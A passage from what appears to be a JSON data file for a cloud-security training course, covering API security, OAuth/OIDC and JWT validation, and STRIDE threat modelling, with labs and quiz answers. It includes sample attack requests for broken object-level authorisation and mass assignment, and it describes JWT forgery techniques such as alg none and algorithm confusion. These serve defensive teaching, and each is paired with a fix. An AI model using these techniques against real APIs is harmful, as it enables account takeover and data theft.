          "**API4 Unrestricted Resource Consumption**: no limits on request rate, page size, upload size or expensive operations, leading to denial of service or large cloud and SMS bills.",
          "**API5 Broken Function Level Authorization**: a normal user can call admin functions, for example `DELETE /api/users/7` or `/api/admin/export`.",
          "**API6 Unrestricted Access to Sensitive Business Flows**: automating a legitimate flow harmfully, such as bots buying all concert tickets or abusing referral bonuses.",
          "**API7 Server Side Request Forgery**: the API fetches a user-supplied URL (webhooks, image import).",
          "**API8 Security Misconfiguration**: missing TLS, verbose errors, permissive CORS, unpatched components.",
          "**API9 Improper Inventory Management**: forgotten old versions (`/v1` still live without the fixes in `/v2`), undocumented debug or staging endpoints exposed.",
          "**API10 Unsafe Consumption of APIs**: trusting data from third-party APIs too much, for example not validating a partner's response or following its redirects blindly."
        ]
      },
      {
        "h": "Worked example: BOLA and mass assignment"
      },
      {
        "code": "# BOLA: logged in as user 41, request user 42's data\nGET /api/v1/users/42/addresses\nAuthorization: Bearer eyJhbGciOi...(token for user 41)\n-> 200 OK  [ {\"line1\":\"12 MG Road\",\"city\":\"Bengaluru\"} ]   # should be 403/404\n\n# Mass assignment: profile update accepts a field the UI never shows\nPATCH /api/v1/users/41\n{\"name\":\"Ravi\",\"role\":\"admin\",\"wallet_balance\":100000}\n-> 200 OK  # server bound every JSON field straight onto the user object",
        "lang": "http"
      },
      "The fixes are in code: for every object, check it belongs to the caller (`WHERE id = ? AND owner_id = ?`); for writes, accept only an explicit allow-list of fields (a DTO, data transfer object, or schema) instead of binding the whole request body; for reads, return only the fields the client needs instead of serialising the full database row.",
      {
        "h": "Controls at the gateway and in the code"
      },
      "An **API gateway** sits in front of the services. Amazon API Gateway can handle: authentication with Cognito user pools, JWT authorizers for HTTP APIs, Lambda authorizers or IAM (SigV4) signing; **throttling** and usage plans with API keys (keys identify clients for quotas; they are not a security control on their own); request validation against a JSON schema; resource policies (for example private APIs reachable only from a VPC endpoint); mutual TLS; and AWS WAF in front of REST APIs. Access logs go to CloudWatch.",
      "But the gateway cannot know that order 1044 belongs to Asha: **object-level and function-level authorisation must be in the application code**. A good split: gateway for authentication, coarse rate limiting, schema validation and WAF; code for authorisation of every object and function, business-flow limits and output filtering.",
      {
        "h": "GraphQL-specific issues"
      },
      "Introspection (the schema query) left enabled in production reveals every type and field. Deeply nested queries or batching many operations in one request can exhaust resources or bypass per-request rate limits on login attempts. Authorisation must be on each resolver, not only on the endpoint. Use query depth and cost limits and disable introspection where it is not needed.",
      {
        "h": "Testing APIs and common mistakes"
      },
      "Testing approach: collect every endpoint (OpenAPI file, JavaScript bundles, mobile app traffic, old versions); create two users of each role; replay each request with the other user's token and IDs (Burp extensions such as Autorize automate this); try extra fields, large page sizes and old versions. Tools: Burp Suite, OWASP ZAP with OpenAPI import, Postman, and practice targets such as OWASP crAPI (completely ridiculous API). Newer API security platforms discover APIs from traffic and flag sensitive data; AI tools can generate test cases from an OpenAPI spec, but you still verify each finding by hand.",
      {
        "ul": [
          "Trusting the client: hiding a button in the app does not protect the endpoint.",
          "Sequential numeric IDs combined with missing ownership checks.",
          "Using API keys as the only authentication for user data.",
          "No rate limits on login, OTP or SMS-sending endpoints, which also costs money.",
          "Old API versions left running, and staging APIs exposed with production data."
        ]
      }
    ],
    "terms": [
      [
        "API",
        "Application programming interface: a defined way for programs to request data or actions from another program."
      ],
      [
        "REST",
        "An API style that exposes resources at URLs and uses HTTP methods to act on them, usually with JSON."
      ],
      [
        "GraphQL",
        "An API query language where the client asks one endpoint for exactly the fields it needs."
      ],
      [
        "gRPC",
        "A high-performance remote procedure call framework using Protocol Buffers over HTTP/2."
      ],
      [
        "OpenAPI specification",
        "A machine-readable description of a REST API's endpoints, parameters and responses, formerly called Swagger."
      ],
      [
        "BOLA",
        "Broken object level authorization: the API does not check that the caller may access the specific object they requested."
      ],
      [
        "Mass assignment",
        "When an API automatically copies all request fields onto an internal object, letting attackers set fields like role or balance."
      ],
      [
        "Excessive data exposure",
        "Returning more data than the client needs and relying on the client to hide it."
      ],
      [
        "DTO",
        "Data transfer object: a defined structure listing exactly which fields an API accepts or returns."
      ],
      [
        "Rate limiting",
        "Restricting how many requests a client can make in a time period to prevent abuse and overload."
      ],
      [
        "API gateway",
        "A service in front of APIs that handles routing, authentication, throttling, validation and logging."
      ],
      [
        "Lambda authorizer",
        "A Lambda function that API Gateway calls to decide whether a request is authorised, returning an IAM policy."
      ],
      [
        "Introspection",
        "A GraphQL feature that lets a client query the full schema of types and fields."
      ],
      [
        "Mutual TLS (mTLS)",
        "TLS where both client and server present certificates, so each side authenticates the other."
      ]
    ],
    "lab": {
      "title": "Find BOLA and mass assignment, then see gateway throttling",
      "cost": "Free tier",
      "steps": [
        "Do the Web Security Academy API testing labs, starting with \"Exploiting an API endpoint using documentation\" and \"Exploiting a mass assignment vulnerability\".",
        "Optional, if you have Docker on your own machine: run OWASP crAPI from its GitHub instructions and find a BOLA flaw by viewing another user's vehicle location.",
        "In AWS, create a Lambda function in Python returning `{\"statusCode\":200,\"body\":\"ok\"}` and an HTTP API in API Gateway with a route `GET /hello` to it.",
        "Set route throttling for the default stage to a rate of 1 and burst of 1 (Stage, Throttling, Edit).",
        "From Git Bash or CloudShell run `for i in $(seq 1 20); do curl -s -o /dev/null -w \"%{http_code} \" https://<api-id>.execute-api.ap-south-1.amazonaws.com/hello; done` and see 429 Too Many Requests appear.",
        "Write, as pseudo-code, the ownership check and allow-listed update fields that would fix the BOLA and mass assignment you exploited.",
        "Clean up: delete the API and the Lambda function."
      ],
      "verify": "The Academy labs are solved, and your curl loop shows a mix of 200 and 429 responses after throttling is set."
    },
    "resources": [
      {
        "t": "OWASP API Security Top 10 2023",
        "u": "https://owasp.org/API-Security/editions/2023/en/0x11-t10/",
        "k": "Docs",
        "free": true
      },
      {
        "t": "OWASP API Security Project",
        "u": "https://owasp.org/www-project-api-security/",
        "k": "Docs",
        "free": true
      },
      {
        "t": "Web Security Academy: API testing",
        "u": "https://portswigger.net/web-security/api-testing",
        "k": "Lab",
        "free": true
      },
      {
        "t": "OWASP REST Security Cheat Sheet",
        "u": "https://cheatsheetseries.owasp.org/cheatsheets/REST_Security_Cheat_Sheet.html",
        "k": "Docs",
        "free": true
      },
      {
        "t": "OWASP crAPI (completely ridiculous API)",
        "u": "https://github.com/OWASP/crAPI",
        "k": "Lab",
        "free": true
      },
      {
        "t": "Security in Amazon API Gateway",
        "u": "https://docs.aws.amazon.com/apigateway/latest/developerguide/security.html",
        "k": "Docs",
        "free": true
      }
    ],
    "check": [
      {
        "q": "What is BOLA and why can't an API gateway fix it?",
        "a": "Broken object level authorization means the API returns or changes an object without checking the caller is allowed to access that specific object, for example by changing an ID in the URL. The gateway can confirm the caller is authenticated, but it does not know which records each user owns. Only the application, with access to the data and business rules, can check ownership on every request."
      },
      {
        "q": "Explain mass assignment and how to prevent it.",
        "a": "Mass assignment happens when a framework binds every field in a request body onto an internal object, so an attacker adds fields like role or isAdmin that the UI never sends. Prevent it by accepting only an explicit allow-list of fields through a DTO or schema, and by marking sensitive fields as read-only. Schema validation at the gateway can also reject unexpected fields."
      },
      {
        "q": "An OTP endpoint has no rate limit. What are the risks?",
        "a": "Attackers can brute-force short OTPs to take over accounts, which is broken authentication. They can also trigger huge numbers of SMS messages, costing money and harassing users, which is unrestricted resource consumption. Fix with per-account and per-IP limits, attempt counters with lockout or delay, OTP expiry, and bot protection."
      },
      {
        "q": "You find /api/v1 and /api/v2 both live, and only v2 has an authorisation fix. What category is this and what do you recommend?",
        "a": "This is improper inventory management, and the v1 endpoint is still exploitable. Recommend keeping an inventory of all API versions and hosts, applying security fixes to every supported version, and retiring old versions with a deprecation plan. Monitor traffic to old versions and block them once clients have moved."
      },
      {
        "q": "Are API keys enough to secure an API that returns user data?",
        "a": "No. API keys identify a calling application for quotas and analytics, are often embedded in mobile apps or front-end code, and do not identify the end user. User data needs real user authentication, such as OAuth 2.0 access tokens, plus object-level authorisation in the code."
      }
    ]
  },
  "w-auth": {
    "bg": "Users once had a separate password for every site, and to connect apps together people even handed one site their password for another (for example to import contacts). That was dangerous, so OAuth was created (OAuth 2.0 published as RFC 6749 in 2012) to let a user grant an app limited access without sharing the password. OAuth only handles authorisation, so OpenID Connect (OIDC, 2014) added a standard identity layer on top for login, and JSON Web Tokens (JWT, RFC 7519) became the common token format. Today Sign in with Google, enterprise single sign-on, Amazon Cognito, IAM Identity Center and even GitHub Actions deploying to AWS (the CI/CD topic) are built on these standards, so a cloud security engineer must be able to read a flow and spot where it can break.",
    "explain": [
      {
        "h": "Authentication versus authorisation"
      },
      "**Authentication (authN)** answers \"who are you?\": passwords, one-time codes, passkeys, certificates. **Authorisation (authZ)** answers \"what are you allowed to do?\": roles, permissions, scopes, ownership checks. Many bugs come from confusing them, for example treating a valid login token as permission to access any record. **Multi-factor authentication (MFA)** combines factors: something you know, have or are. SMS OTPs are better than nothing but can be phished or SIM-swapped; authenticator apps are better; **passkeys** (based on FIDO2/WebAuthn, using a key pair bound to the website) resist phishing because the browser will not use the key on a fake domain.",
      {
        "h": "OAuth 2.0: delegated access"
      },
      "OAuth has four roles: the **resource owner** (the user), the **client** (the app wanting access), the **authorization server** (issues tokens, such as Google, Cognito or Okta) and the **resource server** (the API). The client gets an **access token** limited by **scopes** (for example `read:calendar`) and presents it to the API. The recommended flow for web, mobile and single-page apps is **Authorization Code with PKCE**:",
      {
        "code": "1. App -> browser redirect to authorization server:\n   GET https://auth.example.in/authorize?response_type=code&client_id=app123\n       &redirect_uri=https://app.example.in/callback&scope=openid%20profile\n       &state=Xy7...random&code_challenge=E9Mel...&code_challenge_method=S256\n2. User logs in and consents.\n3. Authorization server -> redirect to https://app.example.in/callback?code=SplxlO...&state=Xy7...\n4. App checks state matches, then (back channel) POST /token with code + code_verifier\n5. Authorization server returns access_token (+ id_token for OIDC, + refresh_token)",
        "lang": "text"
      },
      "**PKCE** (Proof Key for Code Exchange, pronounced \"pixie\") makes the client create a random secret (code verifier) and send only its hash (code challenge) at the start; only the real client can redeem the code. The **state** parameter ties the response to the user's own request, stopping CSRF against the login flow. The **Client Credentials** flow is for machine-to-machine calls with no user. The older **Implicit** flow (tokens in the URL) and **Resource Owner Password Credentials** flow are deprecated by the OAuth 2.0 Security Best Current Practice (RFC 9700, 2025). **Refresh tokens** get new access tokens without logging in again; they are long-lived and must be protected, rotated and revocable.",
      {
        "h": "OpenID Connect: login on top of OAuth"
      },
      "OIDC adds the `openid` scope and an **ID token**, a JWT that tells the client who the user is (`sub`, the subject identifier, plus claims like email). Rule: the **ID token is for the client** to log the user in; the **access token is for the API**. An API should not accept ID tokens as access tokens. OIDC also defines discovery (`/.well-known/openid-configuration`) and the JWKS endpoint where public signing keys are published. **SAML 2.0**, an older XML-based standard, does the same single sign-on job in many enterprises, including federation into IAM Identity Center.",
      {
        "h": "JWT structure and validation"
      },
      "A JWT is three Base64URL-encoded parts separated by dots: header, payload, signature. The payload is **encoded, not encrypted**: anyone can read it, so never put secrets in it.",
      {
        "code": "Header:  {\"alg\":\"RS256\",\"typ\":\"JWT\",\"kid\":\"key-2026-01\"}\nPayload: {\"iss\":\"https://auth.example.in\",\"sub\":\"user-41\",\"aud\":\"orders-api\",\n          \"exp\":1767225600,\"iat\":1767222000,\"scope\":\"orders:read\"}\nSignature: RSASHA256(base64url(header) + \".\" + base64url(payload), private_key)",
        "lang": "text"
      },
      "An API must validate every token: the signature, using the algorithm it **expects** (not whatever the header says) and a key from the trusted issuer's JWKS; `iss` is the expected issuer; `aud` is this API; `exp` has not passed (allow small clock skew); then check scopes and object-level permissions. Classic JWT attacks:",
      {
        "ul": [
          "**alg: none**: the attacker removes the signature and sets the algorithm to none; vulnerable libraries accept it.",
          "**Algorithm confusion**: switching RS256 to HS256 so the server verifies an HMAC using its public key as the secret, which the attacker knows.",
          "**Weak HMAC secrets** that can be cracked offline with tools like hashcat.",
          "**kid or jku injection**: header fields that make the server fetch a key from an attacker's URL or file path.",
          "No expiry or very long expiry, and no way to revoke a stolen token."
        ]
      },
      {
        "h": "Common mistakes and the cloud angle"
      },
      {
        "ul": [
          "Open redirects or loosely matched `redirect_uri` values (prefix or wildcard matching), letting attackers steal authorisation codes. Register exact redirect URIs.",
          "Missing or unchecked `state`, enabling login CSRF.",
          "Storing tokens in `localStorage`, where any XSS can read them. Prefer HttpOnly cookies set by a back end (the BFF, backend-for-frontend, pattern) for browser apps.",
          "Validating only that a token is well-formed but not `aud`, so a token issued for another app works here.",
          "Over-broad scopes. Ask for the least needed."
        ]
      },
      "In AWS: Amazon Cognito user pools issue OIDC tokens for your apps; API Gateway JWT authorizers check `iss`, `aud` and scopes; IAM OIDC identity providers let GitHub Actions, EKS pods and other workloads exchange their tokens for temporary AWS credentials with `AssumeRoleWithWebIdentity`, where the role's trust policy must check the `sub` claim so only your repository and branch can assume it. AI agents calling tools increasingly use OAuth too, which brings the same risks of over-broad scopes and token leakage."
    ],
    "terms": [
      [
        "Authentication (authN)",
        "Verifying who a user or system is."
      ],
      [
        "Authorisation (authZ)",
        "Deciding what an authenticated user or system is allowed to do."
      ],
      [
        "Passkey",
        "A phishing-resistant login credential based on FIDO2/WebAuthn public-key cryptography, bound to a specific website."
      ],
      [
        "OAuth 2.0",
        "A framework (RFC 6749) that lets a user grant an application limited access to their resources on another service without sharing their password."
      ],
      [
        "Authorization server",
        "The OAuth component that authenticates the user and issues tokens."
      ],
      [
        "Access token",
        "A credential the client presents to an API, limited by scopes and an expiry time."
      ],
      [
        "Scope",
        "A named permission requested by an OAuth client, such as read:calendar."
      ],
      [
        "Refresh token",
        "A longer-lived token used to obtain new access tokens without the user logging in again."
      ],
      [
        "PKCE",
        "Proof Key for Code Exchange: an OAuth extension that binds the authorisation code to the client that started the flow, preventing code theft."
      ],
      [
        "state parameter",
        "A random value sent at the start of an OAuth flow and checked at the end to prevent CSRF and mix-ups."
      ],
      [
        "OpenID Connect (OIDC)",
        "An identity layer on OAuth 2.0 that adds login and an ID token describing the user."
      ],
      [
        "ID token",
        "An OIDC JWT that tells the client application who the user is. Not meant to be sent to APIs."
      ],
      [
        "JWT",
        "JSON Web Token: a compact token made of a header, payload of claims and signature, encoded in Base64URL."
      ],
      [
        "JWKS",
        "JSON Web Key Set: a published list of an issuer's public keys used to verify its token signatures."
      ],
      [
        "SAML 2.0",
        "An XML-based standard for single sign-on, widely used in enterprises."
      ]
    ],
    "lab": {
      "title": "Decode, attack and correctly validate JWTs",
      "cost": "Free",
      "steps": [
        "Open jwt.io's debugger, paste the example token, and identify header, payload and signature. Change a payload field and note the signature becomes invalid.",
        "In Web Security Academy, solve \"JWT authentication bypass via unverified signature\" and \"JWT authentication bypass via flawed signature verification\" (the alg none case) using Burp Repeater.",
        "Solve the Academy lab \"Authentication bypass via OAuth implicit flow\" and write one sentence on why the implicit flow is deprecated.",
        "Write a small Python validator using the PyJWT library in a virtual environment on your own machine (`python -m venv venv`, then `pip install pyjwt cryptography` inside it): call `jwt.decode(token, key, algorithms=[\"RS256\"], audience=\"orders-api\", issuer=\"https://auth.example.in\")`.",
        "Generate test tokens with a local RSA key pair (`openssl genrsa -out priv.pem 2048` and `openssl rsa -in priv.pem -pubout -out pub.pem`) and check that your validator rejects a token with the wrong aud, an expired exp, and alg set to HS256.",
        "Read the trust policy of the GitHub OIDC role from your CI/CD topic and confirm it checks `token.actions.githubusercontent.com:sub` for your exact repository and branch."
      ],
      "verify": "The three Academy labs are solved, and your validator accepts a good token but raises errors for wrong audience, expired token and the HS256 token."
    },
    "resources": [
      {
        "t": "OAuth 2.0 (oauth.net)",
        "u": "https://oauth.net/2/",
        "k": "Docs",
        "free": true
      },
      {
        "t": "RFC 9700: Best Current Practice for OAuth 2.0 Security",
        "u": "https://datatracker.ietf.org/doc/html/rfc9700",
        "k": "Docs",
        "free": true
      },
      {
        "t": "How OpenID Connect works (OpenID Foundation)",
        "u": "https://openid.net/developers/how-connect-works/",
        "k": "Docs",
        "free": true
      },
      {
        "t": "Introduction to JSON Web Tokens (jwt.io)",
        "u": "https://jwt.io/introduction",
        "k": "Docs",
        "free": true
      },
      {
        "t": "Web Security Academy: JWT attacks",
        "u": "https://portswigger.net/web-security/jwt",
        "k": "Lab",
        "free": true
      },
      {
        "t": "Web Security Academy: OAuth 2.0 authentication vulnerabilities",
        "u": "https://portswigger.net/web-security/oauth",
        "k": "Lab",
        "free": true
      },
      {
        "t": "OWASP Authentication Cheat Sheet",
        "u": "https://cheatsheetseries.owasp.org/cheatsheets/Authentication_Cheat_Sheet.html",
        "k": "Docs",
        "free": true
      },
      {
        "t": "OWASP OAuth 2.0 Protocol Cheat Sheet",
        "u": "https://cheatsheetseries.owasp.org/cheatsheets/OAuth2_Cheat_Sheet.html",
        "k": "Docs",
        "free": true
      }
    ],
    "check": [
      {
        "q": "What is the difference between OAuth 2.0 and OpenID Connect?",
        "a": "OAuth 2.0 is for delegated authorisation: it gives a client an access token to call an API on the user's behalf, but it does not define who the user is. OpenID Connect adds an identity layer with the openid scope, an ID token describing the user, and standard discovery and user info endpoints. Use OIDC for login and OAuth access tokens for API access."
      },
      {
        "q": "Why is PKCE now recommended even for apps that have a client secret?",
        "a": "PKCE binds the authorisation code to the specific client instance that started the flow, so a stolen or injected code cannot be redeemed by anyone else. It protects public clients like mobile and single-page apps that cannot keep secrets, and adds defence against code injection for confidential clients. RFC 9700 recommends it broadly."
      },
      {
        "q": "List what an API must validate in a JWT access token.",
        "a": "The signature, using an allow-listed algorithm and the issuer's trusted key from its JWKS, not trusting the alg header blindly. The iss claim, the aud claim matching this API, and exp and nbf with small clock skew. Then the scopes or roles for the action, and finally object-level authorisation in the business logic."
      },
      {
        "q": "A team stores JWT access tokens in localStorage in their React app. What is the risk and an alternative?",
        "a": "Any XSS bug lets an attacker's script read localStorage and steal the token, which then works from anywhere until it expires. An alternative is the backend-for-frontend pattern, where a server component holds tokens and the browser only has an HttpOnly, Secure, SameSite session cookie. Short token lifetimes and a strong CSP also reduce the impact."
      },
      {
        "q": "How does GitHub Actions get AWS credentials without stored keys, and what is the key security check?",
        "a": "The workflow requests an OIDC token from GitHub, then calls AssumeRoleWithWebIdentity on an AWS role that trusts GitHub's OIDC provider, receiving short-lived credentials. The key check is the role's trust policy conditions on aud (sts.amazonaws.com) and sub, restricting it to the exact repository and branch or environment. Without a sub condition, any GitHub repository could assume the role."
      }
    ]
  },
  "w-threat": {
    "bg": "Finding vulnerabilities after code is written is slow and expensive; designing them out is cheaper. Threat modelling is the structured way to ask \"what could go wrong with this design?\" before or while building it. Microsoft popularised it in the early 2000s as part of its Security Development Lifecycle (SDL), introduced after a wave of worms hit Windows, and its engineers created the STRIDE method. Since then the idea of a secure software development lifecycle has spread through frameworks such as NIST's Secure Software Development Framework (SSDF) and OWASP SAMM, and government buyers increasingly ask suppliers to attest to secure development. Cloud security engineers run threat-modelling sessions for new services, so this is a core, very interview-friendly skill.",
    "explain": [
      {
        "h": "The four questions"
      },
      "The Threat Modeling Manifesto summarises the whole practice in four questions: **What are we working on? What can go wrong? What are we going to do about it? Did we do a good enough job?** Everything else is technique. You do not need special software; a whiteboard and the right people (developer, architect, product owner, security) are enough to start.",
      {
        "h": "Step 1: draw the system as a data flow diagram"
      },
      "A **data flow diagram (DFD)** shows **external entities** (users, partner systems), **processes** (your services), **data stores** (databases, buckets, queues) and **data flows** (arrows labelled with protocol and data). Then draw **trust boundaries**: lines where the level of trust changes, such as internet to load balancer, app to database, your account to a third-party API. Threats cluster at trust boundaries. Example for an Indian e-commerce checkout:",
      {
        "code": "[Customer browser] --HTTPS--> ( CloudFront + WAF ) --> ( ALB ) --> ( Checkout service on ECS )\n        |  trust boundary: internet / AWS                           |            |\n                                                                    v            v\n                                         [RDS: orders, addresses]   ( Payment gateway API, third party )\n                                                                    |  trust boundary: our account / vendor\n( Checkout service ) --SQS--> ( Email service ) --> [Amazon SES]",
        "lang": "text"
      },
      {
        "h": "Step 2: find threats with STRIDE"
      },
      "For each element and flow, walk through **STRIDE**, where each letter is the opposite of a security property:",
      {
        "ul": [
          "**Spoofing** (breaks authentication): could someone pretend to be the customer, or call the payment callback pretending to be the gateway? Mitigation: strong auth, verified webhook signatures, mTLS.",
          "**Tampering** (breaks integrity): could the price or quantity be changed in the request? Mitigation: compute prices on the server, sign messages.",
          "**Repudiation** (breaks non-repudiation): could a user deny placing an order, with no evidence? Mitigation: audit logs with user, time and request ID, protected from editing.",
          "**Information disclosure** (breaks confidentiality): could order data leak through IDOR, logs or a public bucket? Mitigation: object-level authorisation, encryption, masking.",
          "**Denial of service** (breaks availability): could bots flood checkout or exhaust the payment API quota? Mitigation: WAF rate rules, queues, quotas.",
          "**Elevation of privilege** (breaks authorisation): could a customer reach admin functions, or the email service's role read the orders table? Mitigation: least-privilege roles, function-level checks."
        ]
      },
      "Other methods exist: **PASTA** (Process for Attack Simulation and Threat Analysis, risk-centric and business-driven), **LINDDUN** (for privacy threats, useful for DPDP work), **attack trees** (a goal at the root, ways to achieve it as branches), and **kill chain or MITRE ATT&CK** mapping for detection planning. STRIDE is the one interviewers expect you to know.",
      {
        "h": "Step 3: decide, record and check"
      },
      "For each threat, rate risk (a simple likelihood times impact, high, medium or low, is fine; DREAD and CVSS are other scoring options), then choose: **mitigate** (add a control), **eliminate** (remove the feature or data), **transfer** (for example to an insurer or vendor) or **accept** (documented, with an owner). Record each as a ticket in the team's backlog, not just a document, so it is tracked like any other work. A threat-model record entry looks like: \"T-07, Tampering, client sends unit price in POST /checkout; mitigation: server recalculates price from catalogue; owner: checkout team; status: done in PR 412.\"",
      "Finally, the fourth question: did we do a good enough job? Validate by testing the mitigations (unit tests, DAST, pen tests) and revisit the model when the design changes significantly. A threat model is a living document, ideally stored as code or Markdown beside the service.",
      {
        "h": "The secure SDLC around it"
      },
      "A **secure software development lifecycle (secure SDLC)** puts security activities into every phase rather than one test at the end, often called **shifting left**:",
      {
        "ul": [
          "**Requirements**: security and privacy requirements, for example from OWASP ASVS and DPDP duties.",
          "**Design**: threat modelling, security design review.",
          "**Implementation**: secure coding standards, IDE plugins, peer code review (Secure code review topic).",
          "**Verification**: SAST, SCA, secrets scanning, DAST, pen testing (Security testing topic).",
          "**Release and deploy**: signed artefacts, IaC scanning, gated pipelines (DevSecOps phase).",
          "**Operate**: monitoring, vulnerability management, incident response, feeding lessons back into requirements."
        ]
      },
      "Frameworks that describe this: **NIST SP 800-218 SSDF** groups practices into prepare the organisation, protect the software, produce well-secured software, and respond to vulnerabilities; **OWASP SAMM** (Software Assurance Maturity Model) lets you measure maturity and plan improvements; Microsoft SDL is the original corporate model. **Security champions**, developers in each team with extra security training, make this scale.",
      {
        "h": "Tools and common mistakes"
      },
      "Tools: whiteboards and draw.io; OWASP Threat Dragon (free); Microsoft Threat Modeling Tool (free, Windows); pytm and Threagile for threat models as code; and the card game Elevation of Privilege for teaching. AI assistants can suggest STRIDE threats from an architecture description and are a fast first draft, but they miss context only the team knows, so treat their output as prompts for discussion. Mistakes: modelling once and never again; boiling the ocean with hundreds of generic threats; doing it without developers; and producing a document with no tracked actions."
    ],
    "terms": [
      [
        "Threat modelling",
        "A structured way to identify what can go wrong in a system's design and decide what to do about it."
      ],
      [
        "Data flow diagram (DFD)",
        "A diagram of external entities, processes, data stores and the data flows between them, used as the basis of a threat model."
      ],
      [
        "Trust boundary",
        "A line in a diagram where data or control passes between parts with different levels of trust."
      ],
      [
        "STRIDE",
        "A threat categorisation: Spoofing, Tampering, Repudiation, Information disclosure, Denial of service, Elevation of privilege."
      ],
      [
        "Repudiation",
        "Being able to deny having performed an action because there is not enough evidence."
      ],
      [
        "Non-repudiation",
        "Having strong enough evidence, such as protected logs or signatures, that someone cannot deny an action."
      ],
      [
        "PASTA",
        "Process for Attack Simulation and Threat Analysis: a seven-stage, risk-centred threat-modelling method."
      ],
      [
        "LINDDUN",
        "A threat-modelling method focused on privacy threats such as linking, identifying and data disclosure."
      ],
      [
        "Attack tree",
        "A diagram with an attacker's goal at the root and the different ways to achieve it as branches."
      ],
      [
        "Risk treatment",
        "The decision for each risk: mitigate, eliminate, transfer or accept."
      ],
      [
        "Secure SDLC",
        "A software development lifecycle with security activities built into every phase."
      ],
      [
        "Shift left",
        "Moving security activities earlier in development, where fixes are cheaper."
      ],
      [
        "NIST SSDF (SP 800-218)",
        "The Secure Software Development Framework, a set of high-level secure development practices from NIST."
      ],
      [
        "OWASP SAMM",
        "Software Assurance Maturity Model: a framework to assess and improve an organisation's software security practices."
      ],
      [
        "Security champion",
        "A developer in a product team who takes extra security responsibility and links the team to the security group."
      ]
    ],
    "lab": {
      "title": "Threat model the 3-tier app you built",
      "cost": "Free",
      "steps": [
        "Take the 3-tier VPC app from the AWS cloud engineering phase project (or Juice Shop if you have not built it).",
        "Install nothing new: use the browser version of OWASP Threat Dragon if it is available from the project page, or draw.io in the browser, or paper.",
        "Draw the DFD: browser, CloudFront or ALB, app tier, database, any S3 bucket, GitHub Actions deploying with OIDC. Mark at least four trust boundaries.",
        "For each element, write at least one STRIDE threat. Aim for 15 to 20 threats in total, including at least two about the CI/CD pipeline.",
        "Rate each high, medium or low, and choose mitigate, eliminate, transfer or accept, naming a concrete AWS or code control from earlier topics.",
        "Turn the top five into GitHub issues in your project repository with the label `threat-model`.",
        "Ask an AI assistant to list STRIDE threats for the same architecture description and compare: note which useful threats you missed and which suggestions are generic or wrong."
      ],
      "verify": "You have a diagram with trust boundaries, a table of at least 15 STRIDE threats with decisions, and five tracked issues in your repository."
    },
    "resources": [
      {
        "t": "Threat Modeling Manifesto",
        "u": "https://www.threatmodelingmanifesto.org/",
        "k": "Docs",
        "free": true
      },
      {
        "t": "OWASP Threat Modeling Cheat Sheet",
        "u": "https://cheatsheetseries.owasp.org/cheatsheets/Threat_Modeling_Cheat_Sheet.html",
        "k": "Docs",
        "free": true
      },
      {
        "t": "OWASP Threat Dragon",
        "u": "https://owasp.org/www-project-threat-dragon/",
        "k": "Tool",
        "free": true
      },
      {
        "t": "Microsoft Threat Modeling Tool",
        "u": "https://learn.microsoft.com/en-us/azure/security/develop/threat-modeling-tool",
        "k": "Tool",
        "free": true
      },
      {
        "t": "NIST SP 800-218: Secure Software Development Framework (SSDF)",
        "u": "https://csrc.nist.gov/pubs/sp/800/218/final",
        "k": "Docs",
        "free": true
      },
      {
        "t": "OWASP SAMM",
        "u": "https://owaspsamm.org/",
        "k": "Docs",
        "free": true
      },
      {
        "t": "Threat modeling resources (Shostack + Associates)",
        "u": "https://shostack.org/resources/threat-modeling",
        "k": "Article",
        "free": true
      }
    ],
    "check": [
      {
        "q": "What is STRIDE? Give one cloud example for each letter.",
        "a": "Spoofing: a forged webhook pretending to be the payment provider. Tampering: changing an order total in the request. Repudiation: no CloudTrail data events, so nobody can prove who deleted objects. Information disclosure: a public S3 bucket. Denial of service: a flood of requests exhausting Lambda concurrency. Elevation of privilege: a Lambda role with iam:PassRole that can become admin."
      },
      {
        "q": "Why are trust boundaries important in a threat model?",
        "a": "Trust boundaries are where data moves between parts with different trust, such as from the internet to your load balancer or from your account to a vendor. Most attacks cross a boundary, so that is where authentication, validation, encryption and logging must be strongest. Marking them focuses the discussion on the threats that matter."
      },
      {
        "q": "A product manager says threat modelling slows the team down. How do you respond?",
        "a": "Keep it light and focused: a one-hour session on the parts of the design that change, with the four questions and STRIDE, producing a few tracked tickets. Design flaws found later cost much more to fix, sometimes needing re-architecture. Show the value with one real finding, and make it routine for significant changes rather than every small one."
      },
      {
        "q": "What does shifting left mean, and does it mean you stop testing in production?",
        "a": "Shifting left means doing security activities earlier, such as threat modelling in design and SAST in pull requests, where fixing is cheaper. It does not replace later controls: you still need DAST, pen tests, runtime monitoring and incident response, because some issues only appear in a running system. Good programmes do both."
      },
      {
        "q": "How would you introduce a secure SDLC in a small startup with no security team?",
        "a": "Start with a few high-value practices: threat modelling for new features, branch protection with peer review, automated SAST, SCA and secrets scanning in CI, and dependency updates. Name a security champion per team and measure progress with something like OWASP SAMM. Add DAST, pen testing and formal requirements such as ASVS as the company grows."
      }
    ]
  },
  "w-testing": {
    "bg": "Manual penetration tests once a year cannot keep up with teams that deploy many times a day, so organisations automate as much security testing as possible and run it in the development pipeline. Static analysis tools for security grew from compiler and lint tools in the 2000s; dynamic scanners grew from web vulnerability scanners; and software composition analysis became essential as applications became mostly open-source libraries, a point driven home by incidents such as Log4Shell in December 2021. Secrets scanning became standard after repeated leaks of cloud keys in public repositories, which bots find within minutes. As a cloud security engineer you will choose, tune and wire these tools into GitHub Actions, and triage what they find.",
    "explain": [
      {
        "h": "The four families of tools"
      },
      {
        "ul": [
          "**SAST (static application security testing)**: reads source code without running it, looking for dangerous patterns, such as user input flowing into a SQL query. White-box.",
          "**DAST (dynamic application security testing)**: attacks a running application from outside over HTTP, like an automated tester. Black-box.",
          "**SCA (software composition analysis)**: lists your open-source dependencies and their versions and matches them against known vulnerabilities (CVEs) and licence rules.",
          "**Secrets scanning**: finds credentials (AWS keys, tokens, private keys, passwords) in code, history, logs and images."
        ]
      },
      "Related tools you will meet: **IAST** (interactive, an agent inside the running app watching data flow during tests), **RASP** (runtime protection inside the app), **IaC scanning** (Checkov, Trivy for Terraform; DevSecOps phase) and **container image scanning** (ECR and Trivy; DevSecOps phase).",
      {
        "h": "SAST: how it works and its limits"
      },
